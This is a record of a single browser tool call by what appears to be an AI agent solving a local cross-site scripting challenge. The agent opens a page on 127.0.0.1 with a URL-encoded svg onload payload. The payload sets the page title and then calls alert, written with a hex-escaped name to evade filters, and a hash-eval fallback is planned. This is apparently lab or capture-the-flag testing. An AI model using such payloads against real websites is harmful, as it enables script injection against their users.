# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~8s, 页面加载完成后 500ms 弹窗触发；若导航超时或 title 未变则换 hash-eval 变体","directly_call_tool_name":"use_browser","directly_call_tool_params":{"headless":"yes","op":"open","session":"ai-browser","timeout":10,"url":"http://127.0.0.1:32863/page?name=%3Csvg%20onload%3Ddocument.title%3D%27XSS_EXEC%27%3BsetTimeout%28function%28%29%7Bwindow%5B%27%5Cx61lert%27%5D%28%27XSS%27%29%7D%2C500%29%3E"},"identifier":"xss_nonblocking_exec_proof","next_movements":[{"content":"加载先写 title 再延迟弹窗的 payload，加载完成后 eval 读取 title='XSS_EXEC' 确证含'XSS'执行","id":"dom_exec_proof","op":"doing"}]}
```

